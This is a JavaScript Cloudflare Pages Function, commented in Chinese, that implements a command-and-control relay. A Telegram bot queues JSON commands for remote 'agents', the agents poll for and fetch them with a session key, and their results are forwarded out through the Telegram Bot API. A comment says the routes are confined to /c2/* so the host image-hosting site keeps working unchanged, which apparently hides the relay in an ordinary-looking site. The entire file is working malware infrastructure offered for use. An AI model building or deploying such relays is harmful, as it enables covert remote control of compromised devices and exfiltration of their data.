// functions/c2/[[path]].js
// C2 Relay —— Cloudflare Pages Functions
// 路由：
//   POST /c2/telegram/webhook   ← Telegram Bot 指令入口
//   GET  /c2/pending/:session   ← Agent 拉取待执行指令
//   POST /c2/result             ← Agent 回传结果 → Telegram
//   POST /c2/heartbeat          ← Agent 心跳
// 只捕获 /c2/*，原有图床任何路由完全不受影响

export async function onRequest(context) {
  const { request, env, params } = context;

  const segments = Array.isArray(params.path) ? params.path : [];
  const sub = "/" + segments.join("/");
  const method = request.method;

  try {
    if (sub === "/telegram/webhook" && method === "POST") {
      return await handleTelegram(request, env);
    }
    if (segments[0] === "pending" && method === "GET") {
      return await handlePending(request, env);
    }
    if (sub === "/result" && method === "POST") {
      return await handleResult(request, env);
    }
    if (sub === "/heartbeat" && method === "POST") {
      return new Response("ok", { status: 200 });
    }
    return new Response("c2 not found", { status: 404 });
  } catch (e) {
    return new Response(`c2 error: ${e.message}`, { status: 500 });
  }
}

// ============================================================
// Telegram webhook
// ============================================================

async function handleTelegram(request, env) {
  const incomingSecret = request.headers.get("X-Telegram-Bot-Api-Secret-Token");
  if (env.TELEGRAM_WEBHOOK_SECRET && incomingSecret !== env.TELEGRAM_WEBHOOK_SECRET) {
    return new Response("forbidden", { status: 403 });
  }

  let update;
  try {
    update = await request.json();
  } catch {
    return new Response("bad json", { status: 400 });
  }

  const msg = update.message || update.channel_post;
  if (!msg || typeof msg.text !== "string") return new Response("ok");

  const chatId = msg.chat && msg.chat.id;
  const text = msg.text.trim();

  if (env.TELEGRAM_CHAT_ID && String(chatId) !== String(env.TELEGRAM_CHAT_ID)) {
    return new Response("ok");
  }

  const m = text.match(/^\/send\s+(\S+)\s+([\s\S]+)$/);
  if (!m) {
    await reply(
      env,
      chatId,
      '用法：/send <sessionKey> <JSON>\n示例：/send abc123 {"module":"sys","method":"info","args":{}}'
    );
    return new Response("ok");
  }

  const sessionKey = m[1];
  let instruction;
  try {
    instruction = JSON.parse(m[2]);
  } catch (e) {
    await reply(env, chatId, `JSON 解析失败：${e.message}`);
    return new Response("ok");
  }

  if (!instruction || typeof instruction !== "object" || Array.isArray(instruction)) {
    await reply(env, chatId, "指令必须是 JSON 对象");
    return new Response("ok");
  }

  if (!instruction.id) {
    instruction.id = `tg-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`;
  }

  if (!env.C2_KV) {
    await reply(env, chatId, "服务端未绑定 C2_KV");
    return new Response("ok");
  }

  const pendingKey = `pending:${sessionKey}`;
  const existing = (await env.C2_KV.get(pendingKey, "json")) || [];
  existing.push(instruction);
  await env.C2_KV.put(pendingKey, JSON.stringify(existing), {
    expirationTtl: 3600,
  });

  await env.C2_KV.put(`result-target:${instruction.id}`, String(chatId), {
    expirationTtl: 3600,
  });

  await reply(env, chatId, `已下发 → ${instruction.id}\n等待设备回传…`);
  return new Response("ok");
}

// ============================================================
// Agent 拉取 pending（取走即删）
// ============================================================

async function handlePending(request, env) {
  const incomingKey = request.headers.get("X-Session-Key");
  const expected = env.C2_SESSION_KEY || env.SESSION_KEY;
  if (!expected || !incomingKey || incomingKey !== expected) {
    return new Response("forbidden", { status: 403 });
  }
  if (!env.C2_KV) return new Response("kv not bound", { status: 500 });

  const key = `pending:${incomingKey}`;
  const data = await env.C2_KV.get(key, "json");

  if (!Array.isArray(data) || data.length === 0) {
    return new Response("[]", {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  }

  await env.C2_KV.delete(key);

  return new Response(JSON.stringify(data), {
    status: 200,
    headers: { "content-type": "application/json" },
  });
}

// ============================================================
// Agent 回传结果 → Telegram
// ============================================================

async function handleResult(request, env) {
  let body;
  try {
    body = await request.json();
  } catch {
    return new Response("bad json", { status: 400 });
  }

  const { id, session, ok, data } = body || {};
  if (!id) return new Response("missing id", { status: 400 });

  const expected = env.C2_SESSION_KEY || env.SESSION_KEY;
  if (expected && session !== expected) {
    return new Response("forbidden", { status: 403 });
  }
  if (!env.C2_KV) return new Response("kv not bound", { status: 500 });

  const chatId = await env.C2_KV.get(`result-target:${id}`);
  if (chatId) {
    let payload;
    try {
      payload = JSON.stringify(data, null, 2);
    } catch {
      payload = String(data);
    }
    const MAX = 3800;
    let text = `${ok ? "✅" : "❌"} ${id}\n\n${payload}`;
    if (text.length > MAX) text = text.slice(0, MAX) + "\n…(truncated)";

    await reply(env, chatId, text);
    await env.C2_KV.delete(`result-target:${id}`);
  }

  return new Response("ok");
}

// ============================================================
// Telegram 发消息
// ============================================================

async function reply(env, chatId, text) {
  if (!env.TELEGRAM_BOT_TOKEN || !chatId) return;
  try {
    await fetch(
      `https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ chat_id: chatId, text }),
      }
    );
  } catch {}
}